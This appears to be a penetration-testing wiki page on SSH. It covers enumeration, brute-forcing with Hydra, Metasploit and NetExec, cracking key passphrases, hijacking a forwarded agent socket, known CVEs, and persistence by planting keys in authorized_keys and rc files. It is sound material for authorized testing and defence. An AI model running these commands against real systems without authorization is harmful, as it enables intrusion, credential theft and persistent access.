---
authors: ShutdownRepo
category: infra
---

# 🛠️ SSH

## Theory

The SSH protocol (Secure Shell) is used to login from one machine to another securely. It offers several options for strong authentication, as it protects the connections and communications security and integrity with strong encryption. This connection can be used for terminal access, file transfers, and for tunneling other applications.

## Practice

### Enumeration

#### Authentication types

The authentication methods offered by the server can be listed by attempting a connection in verbose mode. The list is returned by the server, so it does not prove that a method will succeed for a given account (locked account, PAM restrictions, multi-factor).

```bash
ssh -v $TARGET
# OpenSSH_8.1p1, OpenSSL 1.1.1d  10 Sep 2019
# ...
# debug1: Authentications that can continue: publickey,password,keyboard-interactive
```

A specific method can then be forced, for instance to check whether password authentication is offered for that login attempt.

```bash
ssh -o PreferredAuthentications=password -o PubkeyAuthentication=no $USER@$TARGET
```

#### Banner grabbing

The banner gives the implementation and version of the server, which is the starting point for version-based attacks. It can be altered and distributions backport fixes without changing the version, so the banner is an indication, not a proof of vulnerability.

```bash
nc -nv $TARGET 22
# SSH-2.0-OpenSSH_7.4p1 Debian-10+deb9u7
```

#### Server's public SSH key

```bash
# -t rsa only fetches the RSA host key, drop -t (or use -t ed25519) to get the others
ssh-keyscan -t rsa $TARGET

# fingerprints of the host key types ssh-keyscan requests by default (RSA, ECDSA, Ed25519)
ssh-keyscan $TARGET 2>/dev/null | ssh-keygen -lf -
```

Host key fingerprints are worth comparing across machines. The same key on several hosts indicates a reused key (cloned virtual machine, shared image, or several addresses of the same service): a lead to confirm, not a conclusion (see [weak cryptographic keys](#weak-cryptographic-keys)). Note that `ssh-keyscan` retrieves keys without authenticating the server, so a fingerprint has to be verified through an independent channel before being trusted.

#### Supported algorithms

The key exchange, cipher, MAC and host key algorithms accepted by the server give an idea of the age of the configuration and of the compatibility constraints it has to respect. They do not date the configuration with certainty.

::: tabs

=== ssh-audit

```bash
ssh-audit $TARGET
```

=== nmap

```bash
nmap -p22 -n -sV --script ssh2-enum-algos $TARGET
```

:::

The output is interesting when it lists `ssh-rsa` (SHA-1 signatures, deprecated since OpenSSH 8.8), `diffie-hellman-group1-sha1`, `3des-cbc`, `hmac-md5`, or a mode exposed to Terrapin: `chacha20-poly1305`, or a `*-cbc` cipher combined with a `*-etm@openssh.com` MAC (see [known vulnerabilities](#known-vulnerabilities)). Seeing such a mode does not make the server exploitable by itself: Terrapin also requires an attacker in a man-in-the-middle position, an affected mode actually negotiated, and endpoints without the strict key exchange countermeasure.

#### User enumeration

Some OpenSSH versions answer differently for existing and non-existing users.

```bash
msfconsole
use auxiliary/scanner/ssh/ssh_enumusers
set RHOSTS $TARGET
set USER_FILE /usr/share/wordlists/users.txt
run
```

> [!WARNING]
> This module relies on CVE-2018-15473, fixed in OpenSSH 7.8. On more recent versions, its output is not reliable. Timing-based enumeration (CVE-2016-6210) stops working starting with OpenSSH 7.3. Distribution backports can shift these version boundaries.

#### SSH fuzzing

Fuzzing the SSH service could help to find vulnerabilities. The automated fuzzing is simple but not very targeted so it usually takes a lot of time and could miss some results. A crashing daemon can disrupt the service or active connections, which makes fuzzing risky outside of a lab. The custom and the manual approach is more effective but requires time to become familiar with the target. Here is an example of a custom fuzzing: [Fuzzing the OpenSSH daemon using AFL](https://www.vegardno.net/2017/03/fuzzing-openssh-daemon-using-afl.html).

::: tabs

=== Automated fuzzing

```bash
msfconsole
use auxiliary/fuzzers/ssh/ssh_version_2
set RHOSTS $TARGET
run
```

:::

### Attacks

#### Weak cryptographic keys

Deprecated algorithms are not exploitable by themselves, but they may indicate an outdated or deliberately compatibility-oriented configuration, and can matter in specific conditions (precomputation, downgrade, weak key generation).

Debian and its derivatives shipped a broken OpenSSL random generator between September 2006 and May 2008 (CVE-2008-0166): every SSH key generated with the affected OpenSSL random generator on those systems is predictable and therefore weak. A key found on a target can be compared to the published blacklist.

```bash
# fingerprint of a single key, to compare with the published lists
ssh-keygen -lf key.pub
```

On older Debian systems, the `ssh-vulnkey` command (from the `openssh-blacklist` package, now discontinued) performed that comparison automatically.

Weak Diffie-Hellman groups (`diffie-hellman-group1-sha1`, 1024-bit `moduli`) make the key exchange precomputable for well-resourced attackers, in the same way as the Logjam attack against TLS. RSA keys are not obsolete: what OpenSSH 8.8 disabled by default is the `ssh-rsa` signature algorithm (RSA with SHA-1), while the same RSA key can still be used with `rsa-sha2-256` or `rsa-sha2-512`. Session keys are not concerned, they are derived from the key exchange.

Private key reuse is a frequent finding, with different consequences. A host key shared by several machines links them to the same host identity, which increases the impact of a compromised host key but does not prove that they were cloned together. A user private key reused across hosts or accounts increases the impact of its theft: the same key can be accepted in several places. Reusing a public key, on the other hand, is normal.

#### Authentication bruteforcing

##### Password bruteforcing

::: tabs

=== Hydra

```bash
hydra -l $USER -s 22 -P /usr/share/wordlists/rockyou.txt -t 4 $TARGET ssh
```

=== Metasploit

```bash
msfconsole
use auxiliary/scanner/ssh/ssh_login
set PASS_FILE /usr/share/wordlists/rockyou.txt
set RHOSTS $TARGET
set STOP_ON_SUCCESS true
set username $USER
run
```

=== NetExec

```bash
nxc ssh $TARGET -u users.txt -p 'Password123!'
```

:::

Some common SSH credentials are listed [here](https://github.com/danielmiessler/SecLists/blob/master/Passwords/Default-Credentials/ssh-betterdefaultpasslist.txt) and [here](https://github.com/danielmiessler/SecLists/blob/master/Passwords/Common-Credentials/top-20-common-SSH-passwords.txt).

> [!TIP]
> Keyboard-interactive authentication can behave differently from password authentication (PAM modules, multi-factor). Testing both is worth it.

> [!WARNING]
> Online guessing can lock accounts, saturate PAM and raise alerts. Rate and lockout thresholds should be checked before spraying a production environment.

##### Private key bruteforcing

The passphrase protecting a private key can be recovered offline, which makes a stolen key usable.

```bash
# check whether the key is protected by a passphrase at all
ssh-keygen -y -f $KEY_PATH

# extract the hash from the key and crack it
ssh2john $KEY_PATH > key.hash
john --wordlist=/usr/share/wordlists/rockyou.txt key.hash
hashcat -m 22921 key.hash /usr/share/wordlists/rockyou.txt
```

> [!TIP]
> The hashcat mode depends on the key format: `22921` matches `$sshng$6$` hashes (current OpenSSH format, e.g. ed25519 keys) and `22931` matches `$sshng$1$` (legacy PEM keys). The `ssh2john` output shows which one applies.

#### Key-based authentication abuse

A private key is often the fastest way to move laterally, because it is not tied to a password and has no expiration date of its own. SSH certificates do have a validity period, and keys can be revoked.

```bash
chmod 600 $KEY_PATH
ssh -i $KEY_PATH $USER@$TARGET

# recover the public key matching a private key
ssh-keygen -y -f $KEY_PATH > key.pub
ssh-keygen -lf key.pub
```

The public key can then be searched in `authorized_keys` files and configuration management repositories, or its fingerprint compared with fingerprints computed for the keys found there. The corresponding private key can be tested against other hosts. SSH does not publish the user keys a server accepts, so remote verification requires an authentication attempt.

#### Agent forwarding abuse

When agent forwarding is enabled, the SSH client exposes a socket (`SSH_AUTH_SOCK`) so that the remote host can use the local keys without copying them. An attacker who gets access to that socket can reuse the authentication without knowing any key or password.

```bash
# find the forwarded agent socket
env | grep SSH_AUTH_SOCK
ssh-add -l

# use someone else's socket
SSH_AUTH_SOCK=/tmp/ssh-XXXXXX/agent.1337 ssh-add -l
SSH_AUTH_SOCK=/tmp/ssh-XXXXXX/agent.1337 ssh $USER@$TARGET
```

> [!WARNING]
> The socket is protected by the permissions of the user owning it, and reading it generally requires the same privileges. The agent only signs on request: the private key itself cannot be extracted through it. This technique is mostly used for privilege escalation or pivoting from an already compromised session.

#### Known vulnerabilities

| CVE                         | Affected                                                                                                                                            | Impact                                                                                                                                                                                                                                                                                                      |
| --------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| CVE-2024-6387 (regreSSHion) | OpenSSH 8.5p1 to 9.7p1 on glibc (fixed in 9.8p1), and versions before 4.4p1 never patched for CVE-2006-5051 and CVE-2008-4109 | unauthenticated remote code execution through a race condition in the signal handler. Exploitation requires winning a race over thousands of connections, which the default `LoginGraceTime` (120s) already allows                                                                                          |
| CVE-2023-48795 (Terrapin)   | OpenSSH < 9.6, unless the distribution backported the fix. Requires `chacha20-poly1305` or a `*-cbc` cipher combined with a `*-etm@openssh.com` MAC | prefix truncation of the extension negotiation message (RFC 8308), which can downgrade the client authentication algorithms and disable the keystroke timing countermeasures of OpenSSH 9.5. An attacker in a man-in-the-middle position is required, and an affected algorithm must actually be negotiated |
| CVE-2018-15473              | OpenSSH <= 7.7                                                                                                                                      | user enumeration through malformed authentication requests                                                                                                                                                                                                                                                  |
| CVE-2016-6210               | OpenSSH < 7.3                                                                                                                                       | user enumeration through timing differences                                                                                                                                                                                                                                                                 |
| CVE-2018-10933              | libssh servers (not OpenSSH)                                                                                                                        | authentication bypass                                                                                                                                                                                                                                                                                       |
| CVE-2008-0166               | Debian and derivatives, 2006-2008                                                                                                                   | predictable random generator, weak SSH keys                                                                                                                                                                                                                                                                 |

#### Server misconfigurations

The server configuration (`/etc/ssh/sshd_config` on UNIX-like systems, `%ProgramData%\ssh\sshd_config` on Windows) gives an idea of the impact of a compromised account or key.

| Directive | Risk |
| --- | --- |
| `PermitRootLogin yes` | direct root access with a password or a key |
| `PasswordAuthentication yes` | online password guessing |
| `PermitEmptyPasswords yes` | accounts whose password is empty (a locked account with `!` or `*` is a different case) |
| `AllowTcpForwarding` (default `yes`), `PermitTunnel` | the host can be used as a pivot: a capability to assess rather than a misconfiguration by itself |
| `X11Forwarding yes` | when the client requests it, a compromised remote host can reach the client's X server through the tunnel; `X11UseLocalhost no` makes the proxy listen on all interfaces and widens the exposure |
| `AuthorizedKeysFile` writable by other users | if the file or its parent directory is writable by someone else, keys can be injected (the owner of the account always can). With `StrictModes` enabled (the default), sshd refuses keys stored with unsafe permissions, which limits the impact |
| `AuthorizedKeysCommand` | consulted only when no key is found in `AuthorizedKeysFile`. The program must be root-owned, at an absolute path, and runs as `AuthorizedKeysCommandUser` (mandatory, best set to a dedicated unprivileged user) |

### Persistence

Access can be maintained through the SSH configuration itself, without creating a local account.

::: tabs

=== UNIX-like

```bash
# user key
echo "$PUBLIC_KEY" >> ~/.ssh/authorized_keys

# commands executed at login, before the shell (PermitUserRC must be enabled, default yes)
echo "command" >> ~/.ssh/rc

# server-wide rc file
# /etc/ssh/sshrc

# authorized_keys options restrict the key (from=, command=, no-pty, ...)
# command="id" ssh-rsa AAAA...  # this key can only run id (other capabilities are not disabled)
```

=== Windows

```powershell
# administrators use a dedicated file, with restricted permissions
Add-Content -Path "C:\ProgramData\ssh\administrators_authorized_keys" -Value "$PUBLIC_KEY"
```

:::

`ForceCommand` forces a command for the sessions it applies to (often inside a `Match` block), ignores `~/.ssh/rc`, and is used to restrict access, for instance to SFTP only. It still combines with key authentication through `authorized_keys`, but unlike the `command=` option it is not attached to a specific key, and it only becomes a persistence primitive for an attacker who can already write `sshd_config`. In that case `AuthorizedKeysCommand` is the lever to look at: it runs a program of the attacker's choice when the key lookup falls through to it.

## Resources

[https://hacktricks.wiki/en/network-services-pentesting/pentesting-ssh.html](https://hacktricks.wiki/en/network-services-pentesting/pentesting-ssh.html)

[https://www.openssh.com/releasenotes.html](https://www.openssh.com/releasenotes.html)

[https://www.openssh.com/security.html](https://www.openssh.com/security.html)

[https://www.qualys.com/regresshion-cve-2024-6387/](https://www.qualys.com/regresshion-cve-2024-6387/)

[https://terrapin-attack.com/](https://terrapin-attack.com/)

[https://www.debian.org/security/2008/dsa-1571](https://www.debian.org/security/2008/dsa-1571)
